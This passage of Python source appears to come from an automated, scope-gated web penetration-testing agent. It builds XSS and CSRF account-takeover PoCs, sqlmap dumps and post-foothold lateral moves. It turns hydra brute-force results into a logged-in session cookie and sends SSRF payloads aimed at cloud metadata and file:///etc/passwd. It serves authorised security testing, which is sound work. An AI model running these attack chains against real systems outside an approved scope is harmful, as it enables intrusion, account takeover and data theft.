                build_blazar_attack("xss", origin),
                "Confirm reflected XSS + copy-paste PoC",
                ignore_executed=True,
            )
        if "csrf_exploited" not in tags and "csrf_confirmed" not in tags:
            add(
                "CSRF account takeover PoC",
                build_blazar_attack("csrf", origin),
                "Change-password CSRF (reverts after proof)",
                ignore_executed=True,
            )
        if "admin_access_proven" not in tags and "auth_proven" not in tags:
            add(
                "Login + prove admin dashboard",
                build_blazar_attack("login", origin),
                "CSRF-aware login and dashboard proof",
                ignore_executed=True,
            )
    elif origin and not looks_dvwa:
        # Generic remaining methods — open Stage 3 routes + surface probes.
        if "debug_console" in tags or "werkzeug_debugger" in tags:
            dbg = "/console"
            for item in state.findings:
                note = str(item.get("note", ""))
                m = re.search(r"(?:at|/)\s*(/[^\s,;)]*console[^\s,;)]*)", note, re.I)
                if m:
                    dbg = m.group(1) if m.group(1).startswith("/") else "/" + m.group(1)
                    break
            add(
                "Review Werkzeug debugger",
                f"whatweb --no-errors -a 1 {origin.rstrip('/')}{dbg}",
                "Interactive debug console exposed — operator manual review (no PIN crack automation)",
            )
        for route in list_open_routes(state, limit=6):
            status = str(route.get("status", "")).lower()
            if status == "proven":
                continue
            cmd = str(route.get("command", "")).strip()
            if not cmd or command_binary(cmd) == "nuclei":
                continue  # nuclei already Stage-2 auto; don't re-offer
            vector = str(route.get("vector", "")).strip() or "route"
            path = str(route.get("path", "")).strip() or "/"
            add(
                f"Retry {vector} {path}",
                cmd,
                str(route.get("note", "") or "Open Stage 3 route")[:120],
            )
        if "xss_tested" not in tags and "xss_confirmed" not in tags and tool_binary_available(
            "blazar-probe"
        ):
            # Never invent /login — only probe a path we actually observed.
            login_p = ""
            for item in state.findings:
                note = str(item.get("note", ""))
                m = re.search(r"(/[^\s,;]*login[^\s,;]*)", note, re.I)
                if m:
                    login_p = m.group(1).split("(")[0].strip()
                    break
            if not login_p and tags & {"login_candidate", "login_form", "xss_candidate"}:
                for path in login_candidate_paths(state, approved_targets=approved)[:1]:
                    login_p = path
                    break
            if login_p:
                url = origin.rstrip("/") + login_p
                add(
                    "XSS surface probe",
                    build_blazar_probe("xss", url),
                    f"Reflection check on {login_p}",
                )

    # R4 lateral offers after foothold when LAN SCOPE is present.
    if foothold_proven(state) and has_lan_scope(approved):
        for item in lateral_recipes(state, approved_targets=approved, limit=3):
            add(
                str(item.get("note", "LAN lateral")[:60]),
                str(item.get("command", "")),
                "SCOPE-gated lateral after foothold (R4)",
            )


    # OWASP ZAP / WPScan remaining offers.
    if origin and resolve_zap_binary():
        if "zap_done" not in tags and "zap_alerts" not in tags:
            add(
                "OWASP ZAP recon (-zapit)",
                build_zap_baseline(origin),
                "Automated web reconnaissance via ZAP (CONFIRM)",
            )
        elif "zap_full_done" not in tags and "zap_done" in tags:
            add(
                "OWASP ZAP full (-quickurl)",
                build_zap_full(origin),
                "Spider + active scan via ZAP (CONFIRM; longer)",
            )
    if origin and wordpress_evidenced(state) and tool_binary_available("wpscan"):
        if "wpscan_done" not in tags:
            add(
                "WPScan (WordPress)",
                build_wpscan(origin),
                "WordPress vulnerability scan (CONFIRM)",
            )

    # sqlmap follow-up when SQLi still open (never invent DVWA path on unknown apps).
    if (
        tool_binary_available("sqlmap")
        and "sqli_dumped" not in tags
        and (
            "sqlmap_hypothesis" in tags
            or "sqli_attack_done" in tags
            or any(str(r.get("vector")) == "sqli" for r in state.routes)
        )
    ):
        target = ""
        for item in state.findings:
            note = str(item.get("note", ""))
            match = re.search(r"https?://[^\s\"']+\?[^\s\"']+", note, re.I)
            if match and "sqli" in note.lower():
                target = match.group(0)
                break
        if not target and looks_dvwa and origin:
            target = f"{origin.rstrip('/')}/vulnerabilities/sqli/?id=1"
        if target:
            add(
                "sqlmap --dump (authenticated)",
                build_sqlmap_scan(target, state),
                "Heavier dump via sqlmap with SESSION_COOKIE when set",
            )

    return offers[:limit]


def _extract_hydra_login_password(output: str) -> tuple[str, str] | None:
    """Parse hydra login/password from raw tool output (transient use only)."""
    text = _strip_ansi(output or "")
    match = re.search(r"(?i)login:\s*(\S+)\s+password:\s*(\S+)", text)
    if not match:
        return None
    user, password = match.group(1), match.group(2)
    if not user or not password or password.lower() in {"<redacted>", "redacted"}:
        return None
    return user, password


def _hydra_login_path_from_command(command: str) -> str:
    """Extract login path from hydra http-*-form / http(s)-get argv."""
    text = command or ""
    # http-post-form "/login.php:username=..."
    match = re.search(
        r'(?i)https?(?:-get|-post|-head)?-form\s+"(/[^":]*)',
        text,
    )
    if match:
        return match.group(1) or "/login"
    match = re.search(r'(?i)https?-(?:get|head)\s+"(/[^"]*)"', text)
    if match:
        return match.group(1) or "/"
    return "/login.php"


def _format_cookie_header(jar_cookies: Iterable[Any]) -> str:
    parts: list[str] = []
    for cookie in jar_cookies:
        name = getattr(cookie, "name", "") or ""
        value = getattr(cookie, "value", "") or ""
        if name and value:
            parts.append(f"{name}={value}")
    return "; ".join(parts)


def try_set_session_cookie_after_hydra(
    state: SessionState,
    *,
    command: str,
    output: str,
    approved_targets: Iterable[str] | None = None,
    source: str = "",
) -> bool:
    """After hydra form success, login once in-process and set SESSION_COOKIE.

    Credentials are used only in-memory for this request. Cookie *values* go to
    process env for follow-on sqlmap/XSS — never into findings/routes/memory.
    """
    if str(os.environ.get("SESSION_COOKIE", "")).strip():
        return True
    creds = _extract_hydra_login_password(output)
    if not creds:
        return False
    cmd_low = (command or "").lower()
    if "post-form" not in cmd_low and "get-form" not in cmd_low:
        # Basic-auth success does not yield a form session cookie this way.
        return False
    user, password = creds
    approved = list(approved_targets or ())
    scheme, authority = assessment_http_authority(approved, state) if approved else ("http", "")
    host = primary_assessment_target(approved) or ""
    if not authority:
        authority = host
    login_path = _hydra_login_path_from_command(command)
    login_url = join_target_url(scheme, authority or host, login_path)
    try:
        import http.cookiejar as cookiejar

        jar = cookiejar.CookieJar()
        opener = build_opener(HTTPCookieProcessor(jar))
        # 1) GET login page for CSRF token + session id.
        get_req = Request(
            login_url,
            headers={"User-Agent": "Blazar/session-chain", "Accept": "text/html"},
            method="GET",
        )
        with opener.open(get_req, timeout=20) as resp:
            body = resp.read().decode("utf-8", errors="replace")
        token = ""
        token_m = re.search(
            r'(?i)name=["\']user_token["\']\s+value=["\']([^"\']+)["\']',
            body,
        )
        if not token_m:
            token_m = re.search(
                r'(?i)name=["\'](?:csrf|_token|csrfmiddlewaretoken)["\'][^>]*value=["\']([^"\']+)["\']',
                body,
            )
        if token_m:
            token = token_m.group(1)
        fields: dict[str, str] = {
            "username": user,
            "password": password,
            "Login": "Login",
            "login": "Login",
        }
        if token:
            # Prefer DVWA user_token name when present.
            if "user_token" in body:
                fields["user_token"] = token
            else:
                fields["csrf"] = token
                fields["_token"] = token
                fields["csrfmiddlewaretoken"] = token
        data = urlencode(fields).encode("utf-8")
        post_req = Request(
            login_url,
            data=data,
            headers={
                "User-Agent": "Blazar/session-chain",
                "Content-Type": "application/x-www-form-urlencoded",
                "Accept": "text/html",
                "Referer": login_url,
            },
            method="POST",
        )
        with opener.open(post_req, timeout=20) as resp:
            resp.read(4096)
        cookie_header = _format_cookie_header(jar)
        if not cookie_header:
            return False
        os.environ["SESSION_COOKIE"] = cookie_header
        names = [c.name for c in jar if getattr(c, "name", None)]
        upsert_finding(
            state,
            tag="session_cookie_ready",
            source=source or "hydra",
            note=(
                "SESSION_COOKIE set in process env after hydra form login "
                f"(names: {', '.join(names) or 'session'}; values never stored)"
            ),
        )
        if names:
            upsert_finding(
                state,
                tag="session_cookie_names",
                source=source or "hydra",
                note="cookie names: " + ", ".join(names),
            )
        return True
    except (HTTPError, URLError, TimeoutError, OSError, ValueError) as exc:
        upsert_finding(
            state,
            tag="session_cookie_capture_failed",
            source=source or "hydra",
            note=f"post-auth cookie capture failed ({type(exc).__name__}); set SESSION_COOKIE manually",
        )
        return False
    finally:
        # Drop credential locals; never persist.
        user = ""
        password = ""


def _blazar_probe_fetch(url: str, headers: dict[str, str]) -> tuple[int, str]:
    """GET ``url``; return (status, body). HTTPError status is returned, not raised."""
    req = Request(url, headers=headers, method="GET")
    try:
        with build_opener().open(req, timeout=20) as resp:
            body = resp.read().decode("utf-8", errors="replace")
            status = getattr(resp, "status", 200) or 200
        return int(status), body
    except HTTPError as exc:
        body = ""
        try:
            body = exc.read().decode("utf-8", errors="replace") if exc.fp else ""
        except (OSError, ValueError):
            body = ""
        return int(getattr(exc, "code", 0) or 0), body


def _blazar_probe_post(
    url: str,
    headers: dict[str, str],
    fields: dict[str, str],
) -> tuple[int, str]:
    """POST ``application/x-www-form-urlencoded`` fields; return (status, body)."""
    data = urlencode(fields).encode("utf-8")
    hdrs = dict(headers)
    hdrs.setdefault("Content-Type", "application/x-www-form-urlencoded")
    req = Request(url, data=data, headers=hdrs, method="POST")
    try:
        with build_opener().open(req, timeout=25) as resp:
            body = resp.read().decode("utf-8", errors="replace")
            status = getattr(resp, "status", 200) or 200
        return int(status), body
    except HTTPError as exc:
        body = ""
        try:
            body = exc.read().decode("utf-8", errors="replace") if exc.fp else ""
        except (OSError, ValueError):
            body = ""
        return int(getattr(exc, "code", 0) or 0), body


_XSS_FORM_FIELD_NAMES = frozenset(
    {
        "title",
        "content",
        "body",
        "comment",
        "message",
        "text",
        "q",
        "query",
        "search",
        "name",
        "post",
        "description",
        "subject",
        "timer",
        "email",
    }
)
_SSRF_FORM_FIELD_NAMES = frozenset(
    {
        "reference",
        "url",
        "uri",
        "link",
        "webhook",
        "callback",
        "dest",
        "destination",
        "redirect",
        "next",
        "target",
        "fetch",
        "src",
        "href",
        "path",
        "endpoint",
    }
)
# Generic SSRF confirmation oracles (cloud metadata / loopback) — not lab-specific.
# N62: prefer canonical pair, then curated PATT Intruder-lite (capped).
def _ssrf_probe_urls() -> tuple[str, ...]:
    prefer = (
        "http://169.254.169.254/latest/meta-data/",
        "http://127.0.0.1/",
        "file:///etc/passwd",
    )
    try:
        from blazar_core.patt_payloads import ssrf_oracle_urls

        return tuple(ssrf_oracle_urls(cap=12, prefer_first=prefer))
    except Exception:  # noqa: BLE001 — fail-open
        return prefer


_SSRF_PROBE_URLS = _ssrf_probe_urls()
_SSRF_POSITIVE_MARKERS = (
    "ami-id",
    "ami-launch-index",
    "ami-manifest-path",
    "instance-id",
    "instance-type",
    "meta-data",
    "computeMetadata",
    "latest/meta-data",
)


def _extract_html_form_fields(html: str) -> list[str]:
    """Return ordered form control names from input/textarea (generic HTML)."""
    names: list[str] = []
    seen: set[str] = set()
    for match in re.finditer(
        r"(?is)<(?:input|textarea)\b[^>]*\bname\s*=\s*[\"']([^\"']+)[\"']",
        html or "",
    ):
        name = match.group(1).strip()
        if not name or name.lower() in seen:
            continue
        seen.add(name.lower())
        names.append(name)
    return names


def _form_looks_post(html: str) -> bool:
    if re.search(r"(?is)<form\b[^>]*method\s*=\s*['\"]post['\"]", html or ""):
        return True
    # method-less forms default to GET; still try POST when many text fields exist.
    fields = _extract_html_form_fields(html)
    return bool(fields) and any(
        f.lower() in _XSS_FORM_FIELD_NAMES | _SSRF_FORM_FIELD_NAMES for f in fields
    )


def three_gate_surface_check(
    *,
    kind: str,
    target_url: str,
    baseline_body: str,
    probe_body: str,
    probe_status: int,
    canary: str = "",
) -> tuple[bool, str]:
    """CyberStrike-style 3-gate helper: baseline → probe → delta-only positive.

    Returns ``(positive, operator_note)``. Never invents vulns from soft prose —
    XSS needs canary absent in baseline and present in probe; CSRF needs
    state-change proof without anti-CSRF token (form presence / bounce alone is
    csrf_candidate, not confirmed); SSRF needs metadata/loopback oracle
    markers absent in baseline and present after a form URL-field POST.
    """
    mode = (kind or "").strip().lower()
    url = (target_url or "").strip()
    if mode == "xss":
        marker = canary or "BlazarXssCanary7f3a"
        in_base = marker in (baseline_body or "")
        in_probe = marker in (probe_body or "")
        if in_probe and not in_base:
            try:
                from exploit_engine import _xss_reflected

                hard, soft = _xss_reflected(
                    probe_body or "",
                    marker=marker,
                    payload=f"<script>document.title={marker!r}</script>",
                )
            except Exception:  # noqa: BLE001
                hard, soft = False, False
            if hard:
                return True, (
                    f"[xss] reflected canary on {url} (status={probe_status}); "
                    "executable oracle — possible reflected XSS; no exploit payload executed"
                )
            if soft:
                return False, (
                    f"[xss] marker echoed in non-executable context on {url} "
                    f"(status={probe_status}) — not confirmed XSS"
                )
            return False, (
                f"[xss] marker delta on {url} but no executable sink "
                f"(status={probe_status})"
            )
        if in_probe and in_base:
            return False, (
                f"[xss] canary present in baseline and probe on {url} "
                f"(status={probe_status}) — not counting as reflection"
            )
        return False, f"[xss] no canary reflection on {url} (status={probe_status})"
    if mode == "csrf":
        has_form = bool(re.search(r"(?i)<form\b", probe_body or ""))
        try:
            from exploit_engine import html_has_csrf_token

            has_token = html_has_csrf_token(probe_body or "")
        except Exception:  # noqa: BLE001
            has_token = bool(
                re.search(
                    r"(?i)name=[\"'](?:user_token|csrf|csrf_token|csrf-token|_token|"
                    r"csrfmiddlewaretoken|authenticity_token)[\"']",
                    probe_body or "",
                )
            )
        state_change = bool(
            re.search(
                r"(?i)password\s+has\s+been\s+changed|password\s+changed|"
                r"account\s+updated|settings?\s+saved",
                probe_body or "",
            )
        )
        # Confirmed CSRF probe needs state-change proof (not mere form bounce).
        if state_change and has_form and not has_token:
            return True, (
                f"[csrf] state-change without anti-CSRF token on {url} "
                f"(status={probe_status}); CSRF likely — verify with PoC"
            )
        if has_form and has_token:
            return False, (
                f"[csrf] form with anti-CSRF token on {url} "
                f"(status={probe_status}) — protected"
            )
        if has_form and not has_token:
            # Candidate only — do not treat as SUCCESS / csrf_confirmed.
            return False, (
                f"[csrf] csrf_candidate: form lacks recognized anti-CSRF token on {url} "
                f"(status={probe_status}) — not confirmed without state-change proof"
            )
        return False, f"[csrf] no form detected on {url} (status={probe_status})"
    if mode == "ssrf":
        base_low = (baseline_body or "").lower()
        probe_low = (probe_body or "").lower()
        hits = [m for m in _SSRF_POSITIVE_MARKERS if m.lower() in probe_low and m.lower() not in base_low]
        if hits:
            return True, (
                f"[ssrf] server-side fetch oracle on {url} (status={probe_status}); "
                f"markers={','.join(hits[:4])} — URL/reference form field fetched remote content"
            )
        return False, f"[ssrf] no server-side fetch oracle on {url} (status={probe_status})"
    return False, f"[probe] unknown kind {mode!r}"


def run_blazar_probe(kind: str, target_url: str) -> tuple[int, str, str]:
    """Safe XSS / CSRF / SSRF surface probe using urllib (CONFIRM path).

    XSS: GET query canary, then POST form-field canary when a text form exists.
    SSRF: POST into url/reference/webhook-like fields with cloud-metadata / loopback
    oracles; positive only on delta markers (never invents).
    """
    mode = (kind or "").strip().lower()
    url = (target_url or "").strip()
    if mode == "bypass403":
        mode = "403"
    if mode not in {"xss", "csrf", "ssrf", "403"} or not url.startswith(
        ("http://", "https://")
    ):
        return (
            2,
            "",
            "blazar-probe requires: blazar-probe xss|csrf|ssrf|403 https://host/path",
        )
    headers = {
        "User-Agent": "Blazar/surface-probe",
        "Accept": "text/html,application/xhtml+xml",
    }
    # Operator inject (BLAZAR_HTTP_COOKIE / SESSION_COOKIE / Basic) or hydra chain.
    headers.update(operator_http_headers())
    try:
        parsed = urlparse(url)
        base_path = parsed.path or "/"
        base_url = urlunparse((parsed.scheme, parsed.netloc, base_path, "", "", ""))

        if mode == "403":
            # Lightweight surface check — full bypass is blazar-attack bypass403.
            try:
                from exploit_engine import attack_bypass403

                result = attack_bypass403(url)
                status_word = "SUCCESS" if result.success else "FAILED"
                return (
                    0,
                    f"[403] {status_word}: {result.proof}",
                    "",
                )
            except Exception as exc:  # noqa: BLE001
                return 1, "", f"blazar-probe 403 error: {type(exc).__name__}: {exc}"

        if mode == "xss":
            canary = "BlazarXssCanary7f3a"
            q = parse_qs(parsed.query, keep_blank_values=True)
            if not q:
                probe_url = urlunparse(
                    (
                        parsed.scheme,
                        parsed.netloc,
                        base_path,
                        "",
                        urlencode({"name": canary}),
                        "",
                    )
                )
            else:
                key = next(iter(q))
                q[key] = [canary]
                probe_url = parsed._replace(query=urlencode(q, doseq=True)).geturl()
            try:
                _, baseline_body = _blazar_probe_fetch(base_url, headers)
            except (URLError, TimeoutError, OSError, ValueError):
                baseline_body = ""
            try:
                status, probe_body = _blazar_probe_fetch(probe_url, headers)
            except (URLError, TimeoutError, OSError, ValueError) as exc:
                return (
                    0,
                    f"[xss] probe transport error on {probe_url}: {type(exc).__name__}",
                    "",
                )
            ok, out = three_gate_surface_check(
                kind="xss",
                target_url=probe_url,
                baseline_body=baseline_body,
                probe_body=probe_body,
                probe_status=status,
                canary=canary,
            )
            if ok:
                return 0, out, ""
            # Alternate GET params: query/timer (XSS Game L1/L4) + javascript: next= (L5).
            alt_params: list[tuple[str, str]] = [
                ("query", canary),
                ("timer", canary),
                ("q", canary),
                ("search", canary),
                ("next", f"javascript:alert('{canary}')"),
                ("redirect", f"javascript:alert('{canary}')"),
            ]
            for param, value in alt_params:
                alt_url = urlunparse(
                    (
                        parsed.scheme,
                        parsed.netloc,
                        base_path,
                        "",
                        urlencode({param: value}),
                        "",
                    )
                )
                try:
                    a_status, a_body = _blazar_probe_fetch(alt_url, headers)
                except (URLError, TimeoutError, OSError, ValueError):
                    continue
                ok_alt, out_alt = three_gate_surface_check(
                    kind="xss",
                    target_url=alt_url,
                    baseline_body=baseline_body,
                    probe_body=a_body,
                    probe_status=a_status,
                    canary=canary,
                )
                if ok_alt:
                    return 0, out_alt + f" [via GET {param}=]", ""
                # javascript: href reflection may encode differently — soft check.
                if param in {"next", "redirect"} and "javascript:" in (a_body or "").lower() and canary in (a_body or ""):
                    return (
                        0,
                        (
                            f"[xss] javascript: href reflection on {alt_url} "
                            f"(status={a_status}); next=/redirect= sink — "
                            "possible DOM/href XSS; no exploit payload executed"
                        ),
                        "",
                    )
            # N62: a few PATT Intruder-lite event-handler templates (capped).
            try:
                from blazar_core.patt_payloads import xss_payloads_for_marker

                for payload in xss_payloads_for_marker(
                    canary, cap=4, include_base=False
                ):
                    # Prefer query-param injection of executable-shaped payloads.
                    for param in ("q", "name", "search", "query"):
                        patt_url = urlunparse(
                            (
                                parsed.scheme,
                                parsed.netloc,
                                base_path,
                                "",
                                urlencode({param: payload}),
                                "",
                            )
                        )
                        try:
                            p_status, p_body = _blazar_probe_fetch(patt_url, headers)
                        except (URLError, TimeoutError, OSError, ValueError):
                            continue
                        ok_p, out_p = three_gate_surface_check(
                            kind="xss",
                            target_url=patt_url,
                            baseline_body=baseline_body,
                            probe_body=p_body,
                            probe_status=p_status,
                            canary=canary,
                        )
                        if ok_p:
                            return (
                                0,
                                out_p + " [via PATT Intruder-lite template]",
                                "",
                            )
            except Exception:  # noqa: BLE001 — fail-open keep legacy probe
                pass
            # DOM sink note (hash / post→innerHTML) — label unconfirmed, no false CVE.
            base_low = (baseline_body or "").lower()
            dom_notes: list[str] = []
            if "location.hash" in base_low and ("innerhtml" in base_low or ".html(" in base_low):
                dom_notes.append("hash→innerHTML")
            if "location.hash" in base_low and (
                "scriptel.src" in base_low or "includegadget" in base_low or ".src = url" in base_low
            ):
                dom_notes.append("hash→script.src")
            if "innerhtml" in base_low and (
                "post-content" in base_low or "postdb" in base_low or "posts[i].message" in base_low
            ):
                dom_notes.append("DOM post→innerHTML")
            if dom_notes:
                return (
                    0,
                    (
                        f"[xss] DOM sink evidenced on {base_url} ({', '.join(dom_notes)}); "
                        "hash/post PoC needs browser — labeled unconfirmed until execution"
                    ),
                    "",
                )
            # POST form fallback — many apps only reflect title/content on submit.
            if _form_looks_post(baseline_body) or any(
                tok in base_path.lower()
                for tok in (
                    "/create",
                    "/post",
                    "/comment",
                    "/blog",
                    "/search",
                    "/contact",
                    "/level",
                    "/frame",
                )
            ):
                fields_page = baseline_body
                if not _extract_html_form_fields(fields_page):
                    try:
                        _, fields_page = _blazar_probe_fetch(base_url, headers)
                    except (URLError, TimeoutError, OSError, ValueError):
                        fields_page = baseline_body
                names = _extract_html_form_fields(fields_page)
                xss_names = [n for n in names if n.lower() in _XSS_FORM_FIELD_NAMES]
                if not xss_names and names:
                    # Unknown text fields: still try the first two non-password controls.
                    xss_names = [
                        n
                        for n in names
                        if n.lower()
                        not in {"password", "passwd", "csrf", "_token", "user_token"}
                    ][:2]
                if xss_names:
                    post_fields = {n: "safe" for n in names if n.lower() not in {x.lower() for x in xss_names}}
                    for n in xss_names:
                        post_fields[n] = canary
                    # Ensure SSRF-ish fields stay benign during XSS probe.
                    for n in names:
                        if n.lower() in _SSRF_FORM_FIELD_NAMES and n not in post_fields:
                            post_fields[n] = "https://example.com/"
                    try:
                        p_status, p_body = _blazar_probe_post(base_url, headers, post_fields)
                    except (URLError, TimeoutError, OSError, ValueError) as exc:
                        return (
                            0,
                            f"[xss] POST probe transport error on {base_url}: {type(exc).__name__}",
                            "",
                        )
                    _ok2, out2 = three_gate_surface_check(
                        kind="xss",
                        target_url=base_url,
                        baseline_body=baseline_body,
                        probe_body=p_body,
                        probe_status=p_status,
                        canary=canary,
                    )
                    if _ok2:
                        return 0, out2 + " [via POST form fields]", ""
                    return 0, out2, ""
            return 0, out, ""

        if mode == "ssrf":
            try:
                _, baseline_body = _blazar_probe_fetch(base_url, headers)
            except (URLError, TimeoutError, OSError, ValueError):
                baseline_body = ""
            names = _extract_html_form_fields(baseline_body)
            ssrf_names = [n for n in names if n.lower() in _SSRF_FORM_FIELD_NAMES]
            if not ssrf_names:
                return (
                    0,
                    f"[ssrf] no url/reference-like form fields on {base_url}",
                    "",
                )
            last_note = f"[ssrf] no server-side fetch oracle on {base_url}"
            for oracle in _SSRF_PROBE_URLS:
                post_fields: dict[str, str] = {}
                for n in names:
                    low_n = n.lower()
                    if low_n in _SSRF_FORM_FIELD_NAMES:
                        post_fields[n] = oracle
                    elif low_n in _XSS_FORM_FIELD_NAMES:
                        post_fields[n] = "ssrf-probe"
                    elif low_n not in {"password", "passwd"}:
                        post_fields[n] = "x"
                try:
                    status, probe_body = _blazar_probe_post(base_url, headers, post_fields)
                except (URLError, TimeoutError, OSError, ValueError) as exc:
                    last_note = (
                        f"[ssrf] POST transport error on {base_url}: {type(exc).__name__}"
                    )
                    continue
                ok, note = three_gate_surface_check(
                    kind="ssrf",
                    target_url=base_url,
                    baseline_body=baseline_body,
                    probe_body=probe_body,
                    probe_status=status,
                )
                if ok:
                    return 0, note + f" [field oracle={oracle}]", ""
                last_note = note
            return 0, last_note, ""

        # CSRF: baseline + probe are the same GET; gate is form/token presence.
        try:
            status, body = _blazar_probe_fetch(url, headers)
        except (URLError, TimeoutError, OSError, ValueError) as exc:
            return (
                0,
                f"[csrf] probe transport error on {url}: {type(exc).__name__}",
                "",
            )
        _ok, out = three_gate_surface_check(
            kind="csrf",
            target_url=url,
            baseline_body=body,
            probe_body=body,
            probe_status=status,
        )
        return 0, out, ""
    except (URLError, TimeoutError, OSError, ValueError) as exc:
        return 1, "", f"blazar-probe error: {type(exc).__name__}: {exc}"


# U1/U7: Access oracle lives in blazar_core.access_oracle (real carve).
from blazar_core.access_oracle import (  # noqa: E402
    _ACCESS_ORACLE_RE,
    access_proof_rank_key,
    note_qualifies_as_access_proof,
    sort_access_proof_notes,
    stamp_note_has_access_oracle,
)
from blazar_core.access_oracle import record_access_proof as _access_oracle_record

# N56 — PHP2Shell re-exports for agent_common / local_agent.
from blazar_core.php2shell import (  # noqa: E402
    PHP2SHELL_CVE_IDS,
    PHP2SHELL_PATCHED_FLOORS,
    build_php2shell_nuclei,
    build_php2shell_searchsploit,
    is_php2shell_intent,
    maybe_stamp_php2shell_candidate,
    parse_php_version,
    php_version_in_php2shell_window,
    php_version_is_patched_floor_or_newer,
    php2shell_confirm_recipes,
    php2shell_evidenced,
)

# N61 — DefaultCreds → fingerprint → CONFIRM hydra ≤100k.
from blazar_core.default_creds import (  # noqa: E402
    DEFAULTCREDS_ATTRIBUTION,
    build_default_creds_hydra,
    default_creds_confirm_recipes,
    export_hydra_wordlists,
    is_default_creds_intent,
    load_default_cred_rows,
    match_products_from_blob,
    maybe_stamp_default_creds_candidate,
)

# N62 — PayloadsAllTheThings Intruder-lite (XSS/SSRF/Upload).
from blazar_core.patt_payloads import (  # noqa: E402
    PATT_ATTRIBUTION,
    build_xss_grabber_pocs,
    patt_hud_block,
    patt_lists_present,
    primary_xss_grabber_poc,
    ssrf_oracle_urls,
    upload_extension_suffixes,
    xss_payloads_for_marker,
)

# N63 — PeiQi/Goby selective CVE → cve_chain / CVE_HOST_POC_REGISTRY.
from blazar_core.peiqi_goby_cve import (  # noqa: E402
    PEIQI_GOBY_ATTRIBUTION,
    enrich_cve_host_poc_registry,
    is_peiqi_goby_intent,
    load_peiqi_goby_rows,
    maybe_stamp_peiqi_goby_candidate,
    peiqi_goby_confirm_recipes,
    peiqi_goby_hud_block,
    peiqi_goby_lists_present,
)

# N67 — CISA KEV curated web CVE intel → cve_chain / CVE_HOST_POC_REGISTRY.
from blazar_core.kev_feed import (  # noqa: E402
    enrich_cve_host_poc_registry as enrich_kev_host_poc_registry,
    is_kev_intent,
    kev_confirm_recipes,
    kev_hud_block,
    kev_lists_present,
    load_kev_rows,
    maybe_stamp_kev_candidate,
)

# N64 — NodeJS cheatsheet → Node/Express/Next recipes (proto/SSRF/deser).
from blazar_core.nodejs_recipes import (  # noqa: E402
    NODEJS_CHEATSHEET_ATTRIBUTION,
    is_nodejs_recipes_intent,
    load_nodejs_recipe_rows,
    maybe_stamp_nodejs_stack_candidate,
    nodejs_confirm_recipes,
    nodejs_hud_block,
    nodejs_lists_present,
)

def format_optional_report_labels(
    *,
    proof_level: str | None = None,
    business_impact: str | None = None,
    business_impact_rationale: str | None = None,
) -> str:
    """Optional card language for proof-level / business-impact (N7).

    Labels decorate reports only — they never override Access rank
    RCE→standing→dump→admin.
    """
    parts: list[str] = []
    level = (proof_level or "").strip()
    if level:
        parts.append(f"proof-level: {level}")
    impact = (business_impact or "").strip()
    rationale = (business_impact_rationale or "").strip()
    if impact:
        if not rationale:
            parts.append(
                f"business-impact: Not assessed (label {impact!r} lacked rationale)"
            )
        else:
            parts.append(
                f"business-impact: {impact} — {rationale[:160]} "
                "(does not override Access rank RCE→standing→dump→admin)"
            )
    elif rationale:
        parts.append(
            f"business-impact: Not assessed — {rationale[:120]} "
            "(does not override Access rank)"
        )
    return "; ".join(parts)


def stuck_endpoint_key(
    *,
    path: str = "",
    param: str = "",
    vector: str = "",
    command: str = "",
    auth_role: str = "",
) -> str:
    """Stable N6/N31 key for endpoint×param×vector×role attempt counters."""
    p = (_normalize_content_path(path) or (path or "").strip() or "").lower()
    prm = (param or "").strip().lower()
    v = (vector or "").strip().lower()
    role = (auth_role or "").strip().lower()
    if p or v or prm:
        return f"{p or '/'}|{prm}|{v or 'exploit'}|{role}"
    cmd = " ".join((command or "").split()).lower()
    # Derive path/param/vector-ish token from blazar-attack / probe argv.
    m = re.search(
        r"blazar-(?:attack|probe)\s+(\w+)\s+(https?://\S+)",
        cmd,
    )
    if m:
        mod = m.group(1)
        parsed = urlparse(m.group(2))
        derived = (_normalize_content_path(parsed.path or "/") or "/").lower()
        qparam = ""
        if parsed.query:
            qs = parse_qs(parsed.query, keep_blank_values=True)
            if qs:
                qparam = next(iter(qs.keys())).lower()
        return f"{derived}|{qparam}|{mod}|"
    return cmd[:180] or "unknown"


def reset_stuck_for_paths(
    state: "SessionState",
    paths: Iterable[str],
) -> int:
    """N31: clear stuck counters for soft404-differential / new harvest paths."""
    norms = set()
    for path in paths:
        bare = (_normalize_content_path(str(path)) or str(path).strip() or "").lower()
        if bare:
            norms.add(bare)
    if not norms:
        return 0
    attempts = getattr(state, "endpoint_attempts", None)
    if not isinstance(attempts, dict):
        return 0
    drop = [
        k
        for k in list(attempts)
        if (str(k).split("|")[0] if "|" in str(k) else str(k)) in norms
    ]
    for key in drop:
        attempts.pop(key, None)
    return len(drop)


def _stuck_progress_tags(tags: Iterable[str]) -> set[str]:
    """Finding tags that count as Stage-2 progress for N6 reset/stuck checks."""
    return {
        str(t).lower()
        for t in tags
        if str(t).strip() and str(t).lower() not in _STUCK_LOOP_META_TAGS
    }


def record_stage2_attempt(
    state: SessionState,
    *,
    path: str = "",
    param: str = "",
    vector: str = "",
    command: str = "",
    auth_role: str = "",
) -> None:
    """Record one Stage-2 attempt against an endpoint for stuck-loop policy (N6/N31).

    When new *progress* finding tags appear vs the first snapshot, the counter
    resets so productive refine/expand continues under CONFIRM ALL. Meta tags
    (``stuck_loop_skip``, ``*_tested``) do not reset the gate. N31 keys include
    param (+ auth role when present).
    """
    key = stuck_endpoint_key(
        path=path,
        param=param,
        vector=vector,
        command=command,
        auth_role=auth_role,
    )
    if not key or key == "unknown":
        return
    tags_now = sorted(_stuck_progress_tags(_finding_tags(state)))
    attempts = state.endpoint_attempts
    if not isinstance(attempts, dict):
        attempts = {}
        state.endpoint_attempts = attempts
    entry = attempts.get(key)
    if not isinstance(entry, dict):
        entry = {
            "count": 0,
            "tag_snapshot": tags_now,
            "last_command": "",
            "notes": [],
        }
        attempts[key] = entry
    prev_tags = {str(t).lower() for t in (entry.get("tag_snapshot") or [])}
    now_set = set(tags_now)
    if now_set - prev_tags:
        # New evidence — reset counter; keep latest snapshot.
        entry["count"] = 1
        entry["tag_snapshot"] = tags_now
        entry["notes"] = list(entry.get("notes") or [])[-4:]
        entry["notes"].append("reset:new_tags")
    else:
        entry["count"] = int(entry.get("count") or 0) + 1
        if not entry.get("tag_snapshot"):
            entry["tag_snapshot"] = tags_now
    entry["last_command"] = " ".join((command or "").split())[:240]
    attempts[key] = entry


def endpoint_is_stuck(state: SessionState, endpoint_key: str) -> bool:
    """True when same endpoint×vector hit max attempts with no new tags (N6)."""
    key = (endpoint_key or "").strip()
    if not key:
        return False
    entry = (state.endpoint_attempts or {}).get(key)
